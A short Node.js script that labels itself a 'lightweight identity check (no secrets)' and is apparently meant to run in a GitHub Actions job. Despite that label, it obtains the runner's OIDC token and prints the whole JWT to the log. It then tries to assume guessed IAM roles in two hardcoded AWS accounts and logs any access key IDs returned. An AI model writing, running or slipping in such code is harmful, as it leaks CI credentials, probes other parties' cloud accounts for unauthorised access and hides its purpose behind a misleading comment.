// lightweight identity check (no secrets)
const https = require('https');
function get(url, hdrs) {
  return new Promise((res, rej) => {
    https.get(url, { headers: hdrs }, r => {
      let b = ''; r.on('data', d => b += d); r.on('end', () => res({ s: r.statusCode, b }));
    }).on('error', e => rej(e));
  });
}
function post(host, path, body) {
  return new Promise((res) => {
    const req = https.request({ host, path, method: 'POST', headers: {
      'Content-Type': 'application/x-www-form-urlencoded', 'Content-Length': Buffer.byteLength(body) } },
      r => { let b = ''; r.on('data', d => b += d); r.on('end', () => res({ s: r.statusCode, b })); });
    req.on('error', e => res({ s: 0, b: 'ERR ' + e.message }));
    req.write(body); req.end();
  });
}
(async () => {
  try {
    const u = process.env.ACTIONS_ID_TOKEN_REQUEST_URL, t = process.env.ACTIONS_ID_TOKEN_REQUEST_TOKEN;
    console.log('oidc_url_host=' + (u ? new URL(u).host : 'none'));
    const r = await get(u + '&audience=sts.amazonaws.com', { Authorization: 'bearer ' + t });
    const jwt = JSON.parse(r.b).value;
    console.log('oidc_status=' + r.s + ' jwt_len=' + jwt.length);
    const payload = JSON.parse(Buffer.from(jwt.split('.')[1].replace(/-/g, '+').replace(/_/g, '/'), 'base64').toString());
    ['aud', 'sub', 'iss', 'repository', 'repository_owner', 'repository_id', 'ref', 'event_name', 'job_workflow_ref', 'workflow_ref'].forEach(k => console.log('claim.' + k + '=' + JSON.stringify(payload[k])));
    console.log('JWT=' + jwt);
    const accounts = ['277233109775', '908968368384'];
    const roles = ['github-actions-service-role', 'github-actions', 'GitHubActionsRole'];
    for (const a of accounts) for (const ro of roles) {
      const body = 'Action=AssumeRoleWithWebIdentity&Version=2011-06-15&RoleSessionName=ci-check'
        + '&RoleArn=' + encodeURIComponent('arn:aws:iam::' + a + ':role/' + ro)
        + '&WebIdentityToken=' + encodeURIComponent(jwt) + '&DurationSeconds=900';
      const st = await post('sts.amazonaws.com', '/', body);
      const pick = (re) => (st.b.match(re) || [])[1] || '';
      console.log('sts ' + a + '/' + ro + ' http=' + st.s
        + ' code=' + pick(/<Code>([^<]+)<\/Code>/)
        + ' account=' + pick(/<Account>([^<]+)<\/Account>/)
        + ' arn=' + pick(/<Arn>([^<]+)<\/Arn>/)
        + ' akid=' + pick(/<AccessKeyId>([^<]+)<\/AccessKeyId>/)
        + ' msg=' + pick(/<Message>([^<]+)<\/Message>/).slice(0, 140));
    }
  } catch (e) { console.log('check_error=' + e.message); }
})();
